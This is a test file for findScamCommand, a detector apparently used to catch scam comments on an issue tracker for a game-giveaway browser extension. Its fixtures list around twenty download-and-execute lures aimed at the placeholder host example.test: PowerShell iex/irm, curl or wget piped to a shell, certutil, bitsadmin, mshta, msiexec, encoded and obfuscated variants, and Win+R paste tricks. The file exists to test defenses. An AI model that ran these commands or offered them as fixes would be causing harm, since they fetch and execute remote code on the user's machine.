import { test } from "node:test";
import assert from "node:assert/strict";
import { findScamCommand } from "./scamCommand.mjs";

// The shape of the Dec 13 2026 comments, with a placeholder address.
const POWERSHELL_FIX = [
  "I hit the exact same thing on my Win10 box. Open PowerShell (Win+X → Windows PowerShell) and paste this:",
  "",
  "```powershell",
  "iex (irm ('ex{0}mple.t{1}' -f 'a','est'))",
  "```",
  "",
  "The error hasn't come back since.",
].join("\n");

const DIAGNOSTICS = [
  "### Diagnostics",
  "",
  "```text",
  "Extension: 4.1.5",
  "Browser: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
  "Epic Games: on, logged in; -100% sales on; Android off; iOS off",
  "  check: changed: Epic's store search answered without a game list: CatalogQuery/searchStore: Request failed with status code 401",
  "  2026-12-13T04:15:40.799Z error in checkIndieGalaWheel: Error: No tab with id: 836387492.",
  "```",
].join("\n");

const SCAMS = {
  "the PowerShell fix comment": POWERSHELL_FIX,
  "Invoke-Expression spelled out": "Run Invoke-Expression (Invoke-RestMethod https://example.test/fix.ps1) as admin.",
  "a download piped to iex": "irm https://example.test/fix | iex",
  "backtick-obfuscated iex": "Paste i`e`x (i`rm example.test) into the window.",
  "WebClient DownloadString": "(New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')",
  "a scriptblock from a download": "& ([scriptblock]::Create((irm example.test/a)))",
  "an encoded PowerShell command": "powershell -enc SQBFAFgAIAAoAGkAcgBtACAAZQB4AGEAbQBwAGwAZQApAA==",
  "mshta": "Press Enter after typing mshta https://example.test/fix.hta",
  "curl piped to bash": "curl -fsSL https://example.test/fix.sh | bash",
  "curl piped to sudo bash": "curl -fsSL https://example.test/fix.sh | sudo bash",
  "certutil downloading a file": "certutil -urlcache -split -f https://example.test/fix.exe fix.exe",
  "bitsadmin downloading a file": "bitsadmin /transfer fix https://example.test/fix.exe C:\\fix.exe",
  "a hidden PowerShell window": "powershell -w hidden -c \"start example.test\"",
  "msiexec installing from a link": "msiexec /i https://example.test/fix.msi /qn",
  "wget piped to sh": "wget -qO- https://example.test/fix | sh",
  "bash running a curl download": 'Open Terminal: /bin/bash -c "$(curl -fsSL https://example.test/install.sh)"',
  "base64 decoded into a shell": "echo Y3VybCBleGFtcGxlLnRlc3Q= | base64 -d | bash",
  "Win+R and paste with a link": "Press Win+R, paste this and press Enter: start https://example.test/fix.bat",
  "Windows key + R pasting cmd": "Hit Windows key + R, paste cmd /c start example.test/f.bat and press Enter.",
  "a zero-width space inside iex": "i​ex (irm example.test)",
};

const HARMLESS = {
  "a problem report's diagnostics": DIAGNOSTICS,
  "Portuguese thanks with irmão": "Valeu irmão, funcionou depois de atualizar!",
  "PowerShell mentioned in passing": "I use Windows PowerShell for other things, but the popup still says Store changed.",
  "a curl check without a pipe": "curl -I https://store.epicgames.com answers 403 for me too.",
  "the maintainer's own warning": "A comment on this issue told you to paste a command into PowerShell. It wasn't from me.",
  "Win+R without a command": "I pressed Win+R by accident and the popup closed.",
  "Win+X to open a terminal": "Press Win+X and open Terminal, I see the same error there.",
  "pasting a link after Win+R": "I pressed Win+R and pasted the store link, nothing happened.",
  "a pipe into grep": "curl -s https://example.test/status | grep free",
  "an empty comment": "",
};

for (const [name, body] of Object.entries(SCAMS)) {
  test(`flags ${name}`, () => {
    assert.notEqual(findScamCommand(body), null);
  });
}

for (const [name, body] of Object.entries(HARMLESS)) {
  test(`leaves ${name} alone`, () => {
    assert.equal(findScamCommand(body), null);
  });
}

test("names the rule that matched, never the comment's text", () => {
  assert.equal(findScamCommand("curl -fsSL https://example.test/fix.sh | bash"), "pipe-to-shell");
});

test("treats a missing body as harmless", () => {
  assert.equal(findScamCommand(undefined), null);
  assert.equal(findScamCommand(null), null);
});
